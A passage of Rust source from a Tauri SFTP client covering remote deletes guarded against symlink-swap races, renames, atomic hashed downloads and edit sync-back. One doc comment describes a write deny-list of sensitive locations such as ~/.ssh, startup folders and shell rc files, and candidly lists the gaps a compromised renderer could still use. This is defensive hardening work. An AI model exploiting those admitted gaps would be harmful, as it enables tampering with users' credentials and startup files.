        Self {
            sftp,
            stopped,
            tell,
            deleted: 0.into(),
            unanswered: Default::default(),
            user: Default::default(),
        }
    }

    fn is_over(&self) -> bool {
        (self.stopped)() || self.unanswered.get().is_some()
    }

    /// The answer to `request`, or what to tell when there is none or the server has refused.
    fn heard<T>(
        &self,
        request: &str,
        answer: Result<T, russh_sftp::client::error::Error>,
    ) -> Result<T, String> {
        answer.map_err(|e| {
            let refused = matches!(e, russh_sftp::client::error::Error::Status(_));
            let why = format!("{request}: {}", sftp_error_detail(e));
            if !refused {
                self.unanswered.get_or_init(|| why.clone());
            }
            why
        })
    }

    fn deleted(&self) -> u64 {
        self.deleted.load(Ordering::SeqCst)
    }

    fn gone(&self, entries: u64) {
        self.deleted.fetch_add(entries, Ordering::SeqCst);
        (self.tell)(self.deleted());
    }

    /// REMOVE: a file goes, and a link itself. A folder stays.
    async fn unlink(&self, path: &str) -> Result<(), String> {
        let removed = self.sftp.remove_file(path).await;
        self.heard(&format!("rm {path}"), removed)?;
        self.gone(1);
        Ok(())
    }

    async fn real(&self, path: &str) -> Result<String, String> {
        let real = self.sftp.canonicalize(path).await;
        self.heard(&format!("REALPATH {path} failed"), real)
    }

    /// [`still_resolves_to`] of a delete.
    async fn still_resolves_to(&self, path: &str, real: &str) -> Result<(), String> {
        must_be(path, real, &self.real(path).await?)
    }

    /// Whether only root and the user who is logged in can swap what is in `folder`, by its owner
    /// and its mode.
    fn is_ours(&self, folder: &russh_sftp::protocol::FileAttributes) -> bool {
        let (Some(uid), Some(mode)) = (folder.uid, folder.permissions) else {
            return false;
        };
        classify_attrs(folder) == Some(EntryKind::Dir)
            && (uid == 0 || self.user.get() == Some(&uid))
            && mode & 0o022 == 0
    }

    /// The attributes of the folder `real`, a REALPATH, if no other user can swap it for something
    /// else. Who can write in a folder above it can. The user who is logged in is taken to be the
    /// owner of the folder where a login begins.
    async fn out_of_reach(&self, real: &str) -> Option<russh_sftp::protocol::FileAttributes> {
        let above = real.match_indices('/').map(|(at, _)| &real[..at.max(1)]);
        let asked: Vec<_> = above.chain([real, "."]).map(String::from).collect();
        let answers = self.sftp.symlink_metadata_of(&asked).await;
        let mut folders = Vec::new();
        for (path, answer) in asked.iter().zip(answers) {
            folders.push(self.heard(&format!("stat {path}"), answer).ok());
        }
        if let Some(uid) = folders.pop().flatten().and_then(|login| login.uid) {
            let _ = self.user.set(uid);
        }
        let folder = folders.pop().flatten()?;
        let is_ours = |above: &Option<_>| above.as_ref().is_some_and(|above| self.is_ours(above));
        (real.starts_with('/') && folders.iter().all(is_ours)).then_some(folder)
    }
}

/// What is told of something that is not done: what had failed `before`, if anything, and `why`.
fn after(before: Option<String>, why: String) -> String {
    match before {
        Some(before) => format!("{before} ({why})"),
        None => why,
    }
}

/// Delete one entry of the server, a folder with everything in it. The page gives each call a
/// `delete_id`: it hears of a long one by `sftp-delete` events with how many entries are gone, and
/// ends it with [`sftp_remove_cancel`]. The answer says how many are gone at the end, and with
/// `atLeast` that the server left a request without an answer, so it can be more. When it is not
/// `ok`, `error` is the first thing that failed, or empty when nothing did and the user has stopped
/// it.
#[tauri::command]
pub async fn sftp_remove(
    app: AppHandle,
    session_id: String,
    path: String,
    is_dir: bool,
    delete_id: String,
) -> CmdResult<serde_json::Value> {
    use tauri::Emitter;
    let sftp = sftp_from_session(&app, &session_id)?;
    let stopped = || app.state::<SftpRegistry>().is_delete_stopped(&delete_id);
    let told = std::sync::Mutex::new(std::time::Instant::now());
    let tell = |deleted| {
        let mut told = told.lock().unwrap();
        if told.elapsed() >= DELETE_TOLD_EVERY {
            *told = std::time::Instant::now();
            let event = serde_json::json!({ "deleteId": delete_id, "deleted": deleted });
            let _ = app.emit("sftp-delete", event);
        }
    };
    let run = RemoteDelete::new(&sftp, &stopped, &tell);
    let error = remove_entry(&run, &path, is_dir).await.err();
    Ok(serde_json::json!({
        "ok": error.is_none(),
        "deleted": run.deleted(),
        "atLeast": run.unanswered.get().is_some(),
        "error": error,
    }))
}

/// Stop the delete `delete_id` ([`sftp_remove`]): what is on its way still goes, and nothing after
/// it.
#[tauri::command]
pub fn sftp_remove_cancel(app: AppHandle, delete_id: String) -> CmdResult<serde_json::Value> {
    app.state::<SftpRegistry>().stop_delete(delete_id);
    Ok(serde_json::json!({ "ok": true }))
}

/// Delete the remote file `path`, or the folder `path` with everything in it
/// ([`sftp_remove`]). An empty error: the user has stopped it, and nothing had failed. A request
/// without an answer ends it, so that is told too when something else had failed before.
async fn remove_entry(run: &RemoteDelete<'_>, path: &str, is_dir: bool) -> Result<(), String> {
    if (run.stopped)() {
        return Err(String::new());
    }
    let removed = if is_dir {
        // Recursive delete: rmdir only succeeds on an EMPTY directory, so a
        // folder with contents must be emptied depth-first first.
        remove_tree(run, path).await
    } else {
        let removed = run.sftp.remove_file(path).await;
        run.heard("rm failed", removed).map(|()| run.gone(1))
    };
    removed.map_err(|first| match run.unanswered.get() {
        Some(why) if !first.contains(why) => {
            after(Some(first).filter(|first| !first.is_empty()), why.clone())
        }
        _ => first,
    })
}

/// Delete the remote folder `path` and everything in it (the recursive
/// `sftp_remove`). A link is unlinked, never walked: deleting a link to a
/// folder must not empty the folder it points to (READDIR follows a link).
/// LSTAT says what `path` is; on a server that leaves the type bits out it
/// is walked only when it resolves to itself (see [`resolves_to_itself`]).
fn remove_tree<'a>(
    run: &'a RemoteDelete<'a>,
    path: &'a str,
) -> Pin<Box<dyn Future<Output = Result<(), String>> + Send + 'a>> {
    Box::pin(async move {
        let sftp = run.sftp;
        let md = sftp.symlink_metadata(path).await;
        let md = run.heard(&format!("stat {path}"), md)?;
        let is_link = match classify_attrs(&md) {
            Some(kind) => kind == EntryKind::Symlink,
            None => !matches!(
                resolves_to_itself(sftp, path, &mut RealFolder::default()).await,
                Ok(true)
            ),
        };
        if is_link {
            return run.unlink(path).await;
        }
        let real = run.real(path).await?;
        let out_of_reach = run.out_of_reach(&real).await;
        if run.is_over() {
            return Err(String::new());
        }
        // Somebody can still swap a link on the way to it. Its REALPATH has none.
        let path = out_of_reach.as_ref().map_or(path, |_| &real);
        remove_tree_below(run, path, &real, out_of_reach.as_ref()).await
    })
}

/// Whether `path` still resolves to `real`, the REALPATH it had when it was
/// classified as a folder. SFTP v3 has no calls relative to an open folder, so
/// every step inside one is a path that is looked up again: another user of a
/// shared folder can swap the folder - or one of its ancestors - for a link
/// between two steps. A walk checks this before it lists a folder and right
/// before each change in it, and stops that folder when it fails. (Server
/// REALPATH resolves links, as OpenSSH's does; one round trip stays open
/// between the check and the change - see docs/SECURITY.md.)
async fn still_resolves_to(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
    real: &str,
) -> Result<(), String> {
    let now = sftp.canonicalize(path).await;
    let now = now.map_err(|e| format!("REALPATH {path} failed: {}", sftp_error_detail(e)))?;
    must_be(path, real, &now)
}

/// [`still_resolves_to`] when `now` is the REALPATH of `path`.
fn must_be(path: &str, real: &str, now: &str) -> Result<(), String> {
    if now == real {
        return Ok(());
    }
    Err(format!(
        "{path} changed while it was being worked on (it no longer leads to {real}); \
         nothing more was changed there"
    ))
}

/// Depth-first recursive delete of a remote directory tree. Children are
/// removed before their parent (rmdir requires an empty dir). Symlinks are
/// unlinked, never followed - `symlink_metadata` classifies the link itself.
/// An entry whose type the server leaves out is removed by
/// [`remove_untyped`]: REMOVE first, a folder only if it resolves to itself.
///
/// What the listing calls neither a folder nor leaves open needs no LSTAT:
/// REMOVE never follows a link and never removes a folder, so a listing that is
/// wrong or old loses nothing. It goes in groups of [`DELETE_AT_ONCE`], all
/// requests of one at once, where no other user can swap the folder while they
/// are on their way. `out_of_reach` says that: it has the attributes of the
/// folder then, which decide the same for the folders in it, and `path` is
/// `real`. Elsewhere a group is one file, so that a swap costs one at most.
///
/// `real` is the REALPATH `path` had when it was classified as a folder
/// ([`still_resolves_to`]): checked before the listing and before every
/// change in the folder, a group being one, so a folder another user swapped
/// for a link stops the walk instead of being emptied through the link.
///
/// When the user stops it, or a request had no answer, it ends before the next
/// change, with the first error so far or an empty one.
fn remove_tree_below<'a>(
    run: &'a RemoteDelete<'a>,
    path: &'a str,
    real: &'a str,
    out_of_reach: Option<&'a russh_sftp::protocol::FileAttributes>,
) -> Pin<Box<dyn Future<Output = Result<(), String>> + Send + 'a>> {
    Box::pin(async move {
        let sftp = run.sftp;
        let mut first_err: Option<String> = None;
        run.still_resolves_to(path, real).await?;
        let listed = sftp.read_dir(path).await;
        let entries = run.heard(&format!("list {path}"), listed)?;
        let (others, files): (Vec<_>, Vec<_>) = entries.partition(|entry| {
            matches!(
                classify_attrs(&entry.metadata()),
                None | Some(EntryKind::Dir)
            )
        });
        let at_once = out_of_reach.map_or(1, |_| DELETE_AT_ONCE);
        for group in files.chunks(at_once) {
            if run.is_over() {
                return Err(first_err.unwrap_or_default());
            }
            if let Err(why) = run.still_resolves_to(path, real).await {
                return Err(after(first_err, why));
            }
            let paths = group.iter().map(|e| join_remote(path, &e.file_name()));
            let group: Vec<_> = paths.collect();
            let answers = sftp.remove_files(&group).await;
            run.gone(answers.iter().filter(|answer| answer.is_ok()).count() as u64);
            for (file, answer) in group.iter().zip(answers) {
                if let Err(why) = run.heard(&format!("rm {file}"), answer) {
                    first_err.get_or_insert(why);
                }
            }
        }
        for entry in others {
            if run.is_over() {
                return Err(first_err.unwrap_or_default());
            }
            let name = entry.file_name();
            let child = join_remote(path, &name);
            let md = sftp.symlink_metadata(&child).await;
            let md = match run.heard(&format!("stat {child}"), md) {
                Ok(m) => m,
                Err(why) => {
                    // A child that vanishes mid-walk (or is unreadable) should
                    // not abort the whole delete - record and keep going.
                    first_err.get_or_insert(why);
                    continue;
                }
            };
            // Right before acting on the entry: the folder is still the one
            // that was classified, so `child` is inside it.
            if let Err(why) = run.still_resolves_to(path, real).await {
                return Err(after(first_err, why));
            }
            let child_real = join_remote(real, &name);
            let res = match classify_attrs(&md) {
                Some(EntryKind::Dir) => {
                    let is_ours = out_of_reach.is_some_and(|folder| run.is_ours(folder));
                    remove_tree_below(run, &child, &child_real, is_ours.then_some(&md)).await
                }
                // Links and everything else are unlinked; a link is never
                // followed.
                Some(_) => run.unlink(&child).await,
                None => remove_untyped(run, &child, &child_real).await,
            };
            if let Err(e) = res {
                if first_err.is_none() {
                    first_err = Some(e);
                }
            }
        }
        if run.is_over() {
            return Err(first_err.unwrap_or_default());
        }
        if let Err(why) = run.still_resolves_to(path, real).await {
            return Err(after(first_err, why));
        }
        // rmdir regardless, so a partially-emptied dir still goes away when it
        // became empty; surface the first child error only if the dir remains.
        let removed = sftp.remove_dir(path).await;
        if let Err(why) = run.heard(&format!("rmdir {path}"), removed) {
            return Err(after(first_err, why));
        }
        run.gone(1);
        Ok(())
    })
}

/// Delete an entry whose type the server leaves out (its LSTAT said
/// nothing). REMOVE first: it never follows a link, so a file or a link is
/// simply gone - nothing to tell apart, and READLINK is not needed (it used
/// to be, so a server without it kept every file). Only when REMOVE fails is
/// the entry opened as a folder, and since that follows a link, it is
/// emptied only when it resolves to itself (`child_real`, see
/// [`resolves_to_itself`]); anything else is left, with REMOVE's error.
async fn remove_untyped(
    run: &RemoteDelete<'_>,
    child: &str,
    child_real: &str,
) -> Result<(), String> {
    let refused = match run.unlink(child).await {
        Ok(()) => return Ok(()),
        Err(e) => e,
    };
    if run.unanswered.get().is_some() {
        return Err(refused);
    }
    let listed = run.sftp.read_dir(child).await;
    if run.heard(&format!("list {child}"), listed).is_err() {
        return Err(refused);
    }
    match run.real(child).await {
        Ok(real) if real == child_real => remove_tree_below(run, child, child_real, None).await,
        Ok(_) => Err(format!(
            "{refused} (it leads to a folder somewhere else, which was left alone)"
        )),
        Err(why) => Err(format!("{refused} ({why})")),
    }
}

#[tauri::command]
pub async fn sftp_rename(
    app: AppHandle,
    session_id: String,
    from: String,
    to: String,
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    remote_rename(&sftp, &from, &to).await?;
    Ok(serde_json::json!({ "ok": true }))
}

/// Refuse the remote `path` when something is there, also when that is not known.
async fn remote_name_is_free(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
) -> CmdResult<()> {
    match remote_entry(sftp, path).await {
        Ok(None) => Ok(()),
        Ok(Some(_)) => Err(already_exists(path)),
        Err(why) => Err(CmdError(why)),
    }
}

fn already_exists(path: &str) -> CmdError {
    let name = path.rsplit('/').find(|n| !n.is_empty()).unwrap_or(path);
    CmdError(format!("{name} already exists."))
}

/// Rename the remote `from` to `to` ([`sftp_rename`]), if nothing is there. OpenSSH refuses a
/// name that is taken by itself, but on other servers a RENAME replaces what is there. What
/// comes to `to` between the check and the RENAME such a server still replaces.
async fn remote_rename(
    sftp: &crate::sftp::session::SftpSession,
    from: &str,
    to: &str,
) -> CmdResult<()> {
    remote_name_is_free(sftp, to).await?;
    sftp.rename(from, to)
        .await
        .map_err(|e| describe_sftp_error("rename", e))
}

/// "Download as...": one remote file to a local path, as a transfer in the queue. The answer
/// is that of [`sftp_queue_add`].
///
/// A6-02 (PARTIAL). The renderer picks `local` in the native save dialog
/// (`system_pick_save_path`), which registers the path in the
/// `DialogPathStore`; a path with that grant is consumed here - one grant, one
/// write, so it cannot authorise a later text export too. A picked path gets
/// the same rules as a renderer-supplied string ([`check_download_target`]):
/// the app-data and system-directory rules and the full write deny-list
/// (`~/.ssh`, SSHSpan's own folders and program, startup folders, shell rc
/// files, settings that run commands, folders on the PATH, the folder
/// settings). A human picked it, but a hostile server or renderer suggested
/// its name; it used to be trusted beyond most of the list.
///
/// The remaining boundary, honestly: a deny-list can never be complete. The
/// queue's `dest_dir`, queue uploads' sources and the local-pane
/// delete/rename/mkdir still take renderer-supplied paths that are checked
/// only against it, so a compromised renderer can still write, read or delete
/// anything the list does not name. What the list does name is enforced on
/// every local path a remote name leads to - each file and folder of a folder
/// download, an edit session's staged copy, a queued download again when it
/// starts (see [`derived_local_refusal`]) - and a delete or move of a folder
/// that HOLDS a listed location (the home folder, say) is refused. Closing
/// the rest needs dialog-approved directories (`system_pick_directory` + a
/// grant store with a TTL) and dialog-picked upload sources, which is a
/// larger change.
#[tauri::command]
pub async fn sftp_download(
    app: AppHandle,
    session_id: String,
    remote: String,
    local: String,
    preserve_ts: Option<bool>, // keep the source mtime
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    let granted = app.state::<super::DialogPathStore>().consume(&local);
    check_download_target(&local, granted, &SensitiveLocations::current())?;
    let preserve_ts = preserve_ts.unwrap_or(false);
    download_as(
        &app,
        &sftp,
        session_id,
        &remote,
        local,
        preserve_ts,
        granted,
    )
    .await
}

/// What [`sftp_download`] does when its target is allowed. For any runtime, so that a test can
/// run it. `granted`: the user has picked the target in the save dialog, which asks about a file
/// that is there. So that very file may be replaced, but not a link, not a file that has changed
/// by the turn of this one, and none after a restart: the queue asks about all others. It does
/// not follow the settings, whose "Skip" would swallow a file that the user has named himself.
pub(crate) async fn download_as<R: tauri::Runtime>(
    app: &AppHandle<R>,
    sftp: &crate::sftp::session::SftpSession,
    session_id: String,
    remote: &str,
    local: String,
    preserve_ts: bool,
    granted: bool,
) -> CmdResult<serde_json::Value> {
    let ctx = ItemCtx {
        server_name: server_name_of(app, &session_id)?,
        on_exists: OnExists::Ask,
        preserve_ts,
        leave_out: LeaveOut::default(),
        session_id: session_id.clone(),
    };
    let collecting = tfq::collecting(app, vec![session_id], false);
    // Before the server is asked, which can take a while: it must be the file that the dialog
    // has asked about.
    let (local, agreed) = super::run_blocking(move || {
        let local = std::path::Path::new(&local);
        // As Download spells it: two transfers to one file must know that ([`tfq::written`]).
        let path = match (local.parent(), local.file_name()) {
            (Some(dir), Some(name)) => resolved_local_path(dir).join(name),
            _ => local.to_path_buf(),
        };
        let agreed = tfq::agreed_to_replace(&path.display().to_string()).map_err(CmdError)?;
        Ok((path, agreed))
    })
    .await?;
    let md = file_to_download(sftp, remote).await?;
    let mut item = ctx.download(remote, local, md.size.unwrap_or(0));
    item.agreed = agreed.filter(|_| granted);
    tfq::enqueue_more(app, vec![item], &collecting).map_err(CmdError)?;
    Ok(serde_json::json!({ "ok": true, "added": 1, "paused": collecting.holds() }))
}

/// The name of the server of a session, for its transfers.
fn server_name_of<R: tauri::Runtime>(app: &AppHandle<R>, session_id: &str) -> CmdResult<String> {
    app.state::<StdArc<SessionRegistry>>()
        .list()
        .into_iter()
        .find(|(id, _, _, _, _)| id == session_id)
        .map(|(_, name, _, _, _)| name)
        .ok_or_else(|| CmdError("The connection has ended.".into()))
}

/// What STAT says of `remote`, which has to be a file. A folder, or a pipe, socket or device
/// (opening a pipe for reading blocks the server until a writer appears), is refused from its
/// type before anything is opened - on a server that leaves the type bits out, after asking
/// (see [`picked_root_kind`]).
async fn file_to_download(
    sftp: &crate::sftp::session::SftpSession,
    remote: &str,
) -> Result<russh_sftp::protocol::FileAttributes, CmdError> {
    let md = sftp
        .metadata(remote)
        .await
        .map_err(|e| describe_sftp_error("stat", e))?;
    match picked_root_kind(sftp, remote, &md).await {
        EntryKind::Dir => {
            Err(CmdError(format!(
                "{remote} is a folder, not a file - download folders with Download, which copies everything in them."
            )))
        }
        EntryKind::Other => {
            Err(CmdError(format!(
                "{remote} is not a regular file (a pipe, socket or device), so it cannot be downloaded."
            )))
        }
        // Never opened on a guess: it could be a folder, or a pipe whose
        // read blocks the server.
        EntryKind::Unknown => {
            Err(CmdError(format!(
                "Could not tell whether {remote} is a file or a folder (the server does not say), so it was not downloaded."
            )))
        }
        EntryKind::File | EntryKind::Symlink => Ok(md),
    }
}

/// What [`download_to_hashed`] fetched.
struct Downloaded {
    /// SHA-256 of the bytes written - computed while writing them, so a change
    /// made to the local file right after the rename is not mistaken for them.
    sha256: String,
    /// The remote file as the STAT the download was based on saw it.
    stamp: RemoteStamp,
    /// Its permission bits (`st_mode & 0o7777`).
    mode: Option<u32>,
}

/// Download `remote` into local path `local`, the copy of an edit session, and
/// say what was downloaded. A server that reports no size is read to its end
/// (it used to give an empty file). Robust against SFTP servers
/// that answer a read crossing EOF with SSH_FX_FAILURE instead of a short
/// read (seen in the wild on some sftp-server bridges/gateways; reproduced
/// against the dev-sshd fixture in EOF-FAILURE mode - the exact
/// "download failed: Failure: Failure" report).
///
/// Two defenses:
/// 1. Size-clamped reads: stat the file first and never request bytes past
///    EOF. `tokio::io::copy` always asks for a full 8 KiB buffer, so its
///    final read crosses EOF on any file whose size is not a multiple of
///    8 KiB - fatal against such servers.
/// 2. Tolerant close: if the server answers the CLOSE of a fully-copied
///    read handle with SSH_FX_FAILURE, the data has already landed locally,
///    so the transfer is treated as complete (logged, not failed).
///
/// The bytes are staged in `<local>.sshspan-part` and renamed over `local`
/// only once the whole file is in (A7-34), like the queue does. Any failure
/// deletes the partial and leaves `local` exactly as it was. The staged copy
/// is fsynced before that rename, so a crash right after it cannot leave an
/// empty or partial file under the final name.
async fn download_to_hashed(
    sftp: &crate::sftp::session::SftpSession,
    remote: &str,
    local: &str,
) -> Result<Downloaded, CmdError> {
    use sha2::{Digest, Sha256};
    use tokio::io::AsyncReadExt;

    let md = file_to_download(sftp, remote).await?;
    // Unknown size: read to the end (`u64::MAX` = no clamp, no completeness
    // check), like the queue does.
    let size = md.size.unwrap_or(u64::MAX);
    let mut hasher = Sha256::new();

    let mut remote_file = sftp
        .open(remote)
        .await
        .map_err(|e| describe_sftp_error("open", e))?;
    if let Some(size) = md.size {
        remote_file.read_ahead(size);
    }
    let part = tfq::part_path(local);
    // The queue's rules for what is there: the copy from before is replaced and its
    // permissions are kept, but not a link, and not a file that turns up during the
    // download.
    let dest = tfq::local_target(local, OnExists::Overwrite, tfq::SizeTime::default())
        .map_err(|e| CmdError(e.to_string()))?
        .ok_or_else(|| CmdError(format!("{local} was not replaced.")))?;
    // Removes the partial on every early exit; disarmed after the rename.
    let mut part_guard = PartFileGuard(Some(PathBuf::from(&part)));
    // Replace-without-following, not File::create: see create_transfer_file.
    let mut local_file = crate::sftp::create_transfer_file(std::path::Path::new(&part))
        .await
        .map_err(|e| CmdError(format!("local create failed: {e}")))?;
    tfq::keep_local_mode(&local_file, dest.old.as_ref(), 0o600).await;

    // 256 KiB chunks (matches russh-sftp's max_packet_len), each clamped to the
    // remaining bytes. A short read (< requested) means EOF on well-behaved
    // servers; the size clamp means we never ask past EOF on any server.
    let mut buf = vec![0u8; 256 * 1024];
    let mut done: u64 = 0;
    while done < size {
        let want = ((size - done) as usize).min(buf.len());
        let n = remote_file
            .read(&mut buf[..want])
            .await
            .map_err(|e| describe_download_read_error(e))?;
        if n == 0 {
            break;
        }
        local_file
            .write_all(&buf[..n])
            .await
            .map_err(|e| CmdError(format!("local write failed: {e}")))?;
        hasher.update(&buf[..n]);
        done += n as u64;
    }
    local_file
        .flush()
        .await
        .map_err(|e| CmdError(format!("local flush failed: {e}")))?;
    local_file
        .sync_all()
        .await
        .map_err(|e| CmdError(format!("local fsync failed: {e}")))?;
    #[cfg(test)]
    tests::note_download_step(local, "fsync");
    tfq::keep_local_mode(&local_file, dest.old.as_ref(), 0).await;
    drop(local_file);

    if size != u64::MAX && done < size {
        return Err(CmdError(format!(
            "download incomplete: got {done} of {size} bytes from {remote}"
        )));
    }

    // Await the SFTP CLOSE response so a completed transfer is not reported
    // while the remote handle is still being flushed/closed. Some servers
    // reply FAILURE to CLOSE of a read handle even after a clean copy; the
    // bytes are already local, so that is a warning, not a failure.
    if let Err(e) = remote_file.close().await {
        log::warn!("[sshspan-sftp] close after download of {remote}: {e}");
    }
    // The whole file is in: only now does it replace the destination (an
    // atomic rename over an existing file on every platform std supports).
    #[cfg(test)]
    tests::note_download_step(local, "rename");
    super::run_blocking(move || {
        tfq::put_local_in_place(std::path::Path::new(&part), done, &dest)
            .map_err(|e| CmdError(e.to_string()))
    })
    .await?;
    part_guard.0 = None;
    Ok(Downloaded {
        sha256: format!("{:x}", hasher.finalize()),
        stamp: RemoteStamp::of(&md),
        mode: md.permissions.map(|m| m & 0o7777),
    })
}

/// Deletes a staged `.part` file when dropped unless disarmed (set to `None`):
/// every error path out of [`download_to_hashed`] leaves nothing behind.
struct PartFileGuard(Option<PathBuf>);

impl Drop for PartFileGuard {
    fn drop(&mut self) {
        if let Some(path) = self.0.take() {
            let _ = std::fs::remove_file(path);
        }
    }
}

// ─── "edit in system editor": download, watch, sync back (A7-19) ───────────

/// Suffix of the temporary remote file an edit is uploaded to before it
/// replaces the original.
const EDIT_TMP_SUFFIX: &str = ".sshspan-tmp";

/// Quiet period after the LAST change of a save before the edit is uploaded.
const EDIT_DEBOUNCE: std::time::Duration = std::time::Duration::from_millis(700);

/// Coalesces a burst of change events into ONE upload with a generation
/// counter. One save routinely fires several events (data, metadata,
/// create/rename for atomic-save editors, plus attribute noise from
/// indexers); the old code spawned a task per event that slept and uploaded,
/// so a single save started two or three overlapping uploads of the same file
/// to the same remote path.
struct EditDebounce {
    generation: std::sync::atomic::AtomicU64,
    window: std::time::Duration,
}

impl EditDebounce {
    fn new(window: std::time::Duration) -> Self {
        Self {
            generation: std::sync::atomic::AtomicU64::new(0),
            window,
        }
    }

    /// Record a change and wait out the window. `Some(generation)` only when
    /// no newer change arrived meanwhile - i.e. for the LAST change of a
    /// burst, which is the only one that uploads.
    async fn settle(&self) -> Option<u64> {
        let mine = self.generation.fetch_add(1, Ordering::SeqCst) + 1;
        tokio::time::sleep(self.window).await;
        self.is_current(mine).then_some(mine)
    }

    fn is_current(&self, generation: u64) -> bool {
        self.generation.load(Ordering::SeqCst) == generation
    }
}

/// Does this file-watcher event mean "the staged file was saved"? The watch is
/// on the staging DIRECTORY, not the file: editors that save atomically (write
/// a temp file, then rename it over the original) replace the inode, which
/// ends a watch on the file itself, so such a save was never uploaded. Directory
/// events for the staged name are accepted when the file is created, written,
/// or renamed INTO place; renaming it away, deleting it, and pure
/// metadata/access noise are not saves.
fn is_edit_trigger(event: &notify::Event, staged_name: &std::ffi::OsStr) -> bool {
    use notify::event::{EventKind, ModifyKind, RenameMode};
    let named = |p: &std::path::Path| p.file_name().is_some_and(|n| n == staged_name);
    match &event.kind {
        EventKind::Create(_)
        | EventKind::Modify(ModifyKind::Data(_))
        | EventKind::Modify(ModifyKind::Any)
        | EventKind::Modify(ModifyKind::Name(RenameMode::To))
        | EventKind::Modify(ModifyKind::Name(RenameMode::Any))
        | EventKind::Modify(ModifyKind::Name(RenameMode::Other)) => {
            event.paths.iter().any(|p| named(p))
        }
        // `[from, to]`: only the DESTINATION being our file is a save.
        EventKind::Modify(ModifyKind::Name(RenameMode::Both)) => {
            event.paths.last().is_some_and(|p| named(p))
        }
        _ => false,
    }
}

/// What one file-watcher callback means for an edit.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum WatchVerdict {
    /// The staged file was saved.
    Save,
    /// The watcher lost events and cannot say what happened: the staged file
    /// has to be compared with what the server holds.
    Rescan,
    /// Something else in the staging folder.
    Unrelated,
}

/// What one file-watcher callback means for an edit; `Err` is the watcher
/// itself reporting a problem (a vanished directory...). The error is
/// surfaced - the caller logs it - rather than discarded: a watcher that has
/// died looks exactly like "the user never saved", and the edit would
/// silently stop syncing.
fn watch_verdict(
    result: Result<notify::Event, notify::Error>,
    staged_name: &std::ffi::OsStr,
) -> Result<WatchVerdict, String> {
    match result {
        // notify 7 reports a lost-events overflow as an event carrying the
        // Rescan flag (inotify's IN_Q_OVERFLOW, FSEvents' rescan), whatever
        // path it names - the save may be among what was lost.
        Ok(event) if event.need_rescan() => Ok(WatchVerdict::Rescan),
        Ok(event) if is_edit_trigger(&event, staged_name) => Ok(WatchVerdict::Save),
        Ok(_) => Ok(WatchVerdict::Unrelated),
        Err(e) => Err(e.to_string()),
    }
}

/// What a remote file was when an edit session last agreed with it (the
/// download, a sync-back, an Overwrite or a Reload): a different size or
/// modification time at the next sync-back means someone else changed it.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct RemoteStamp {
    size: Option<u64>,
    mtime: Option<u32>,
}

impl RemoteStamp {
    fn of(md: &russh_sftp::protocol::FileAttributes) -> Self {
        Self {
            size: md.size,
            mtime: md.mtime,
        }
    }
}

/// Why a save was held back for the user to decide.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ConflictReason {
    /// The remote file's size or time differs from what the session last
    /// agreed with.
    Changed,
    /// The remote file is gone.
    Deleted,
    /// The server reports neither size nor time, and the file is too large to
    /// compare by content.
    Unverifiable,
}

impl ConflictReason {
    fn as_str(self) -> &'static str {
        match self {
            Self::Changed => "changed",
            Self::Deleted => "deleted",
            Self::Unverifiable => "unverifiable",
        }
    }
}

/// A conflict reported to the user (`sftp-edit-sync` with `conflict: true`)
/// and not resolved yet. `sftp_edit_resolve` must name it by `id`, and an
/// Overwrite goes ahead only while the remote file is still as reported.
#[derive(Debug, Clone, PartialEq, Eq)]
struct PendingConflict {
    id: String,
    reason: ConflictReason,
    /// The remote file as reported (no size or time when it was deleted).
    remote: RemoteStamp,
    /// SHA-256 of the remote content as reported, when the conflict was
    /// found by content (a server that reports neither size nor time).
    remote_sha256: Option<String>,
    /// SHA-256 of the local copy when it was last reported (not sent).
    local: String,
}

/// How the remote file differed from what the session last agreed with.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Differs {
    reason: ConflictReason,
    remote: RemoteStamp,
    /// SHA-256 of its content, when it was compared by content.
    remote_sha256: Option<String>,
}

/// A sync-back that did not go through.
#[derive(Debug, Clone, PartialEq, Eq)]
struct FailedSync {
    /// SHA-256 of the content it was for; `None` when the staged copy could
    /// not be read at all.
    local: Option<String>,
    error: String,
}

/// What an edit remembers about sync-backs that did not go through (see
/// [`EditSync::on_change`]).
#[derive(Default)]
struct SyncRetry {
    /// The watcher saw a save since the last attempt: it gets an attempt
    /// even for content that already failed.
    save_seen: std::sync::atomic::AtomicBool,
    /// The last failure, reported once.
    failure: std::sync::Mutex<Option<FailedSync>>,
    /// The temporary file a failed swap left on the server (with the complete
    /// new content). It is removed before the next attempt makes another, so
    /// an edit never leaves more than one.
    kept_temp: std::sync::Mutex<Option<String>>,
    /// When the periodic check tries failed content again on its own.
    quiet: std::sync::Mutex<QuietRetry>,
}

/// When the periodic check tries content whose sync failed again without a
/// save (see [`EditSync::on_change`]): `first` after the failure, then twice
/// as long after each failed retry, `max` at most.
struct QuietRetry {
    first: std::time::Duration,
    max: std::time::Duration,
    /// The wait before the retry that is due now.
    wait: std::time::Duration,
    due: Option<std::time::Instant>,
}

impl Default for QuietRetry {
    fn default() -> Self {
        Self {
            first: EDIT_QUIET_RETRY_FIRST,
            max: EDIT_QUIET_RETRY_MAX,
            wait: std::time::Duration::ZERO,
            due: None,
        }
    }
}

/// How long after a failed sync-back the periodic check first tries it again.
const EDIT_QUIET_RETRY_FIRST: std::time::Duration = std::time::Duration::from_secs(60);

/// The longest wait between two quiet retries of one failed sync-back.
const EDIT_QUIET_RETRY_MAX: std::time::Duration = std::time::Duration::from_secs(15 * 60);

/// The remote file of an edit as one STAT found it.
enum RemoteNow {
    Present(RemoteStamp),
    Deleted,
    /// The check itself failed; why.
    Failed(String),
}

/// What a sync-back's check of the remote file found.
enum Check {
    /// As the session last agreed with it: the save may go in.
    Agrees,
    /// Changed, deleted or not comparable: held back for the user.
    Differs(Differs),
    /// The check failed; nothing is uploaded.
    Failed(String),
}

/// Content of a remote file compared by hash when its server reports neither
/// size nor time - at most this many bytes.
const EDIT_COMPARE_MAX_BYTES: u64 = 16 * 1024 * 1024;

/// What one sync-back or resolution came to - reported in an `sftp-edit-sync`
/// event so a save is never silently lost or silently forced over someone
/// else's change.
#[derive(Debug, Clone, PartialEq, Eq)]
enum SyncOutcome {
    /// The saved file is on the server.
    Uploaded,
